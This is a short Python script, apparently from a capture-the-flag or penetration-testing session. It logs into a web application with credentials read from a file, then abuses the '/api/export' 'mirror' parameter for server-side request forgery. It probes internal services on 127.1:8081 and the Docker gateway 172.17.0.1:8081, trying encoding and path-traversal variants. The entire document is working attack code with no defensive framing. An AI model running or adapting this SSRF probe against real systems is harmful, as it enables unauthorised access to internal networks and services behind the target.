from h import S, txt
import json
s=S(); u,p=open("cred.txt").read().split(); s.post("/login",{"username":u,"password":p})
def ssrf(url):
    st,hd,bd=s.req("POST","/api/export",json.dumps({"mirror":url}),{"Content-Type":"application/json"})
    return txt(bd)
print(ssrf("http://127.1:8081/health"))
print()
print(ssrf("http://127.1:8081/%FF"))
print()
print(ssrf("http://127.1:8081/health/../health"))
print()
print(ssrf("http://172.17.0.1:8081/health"))
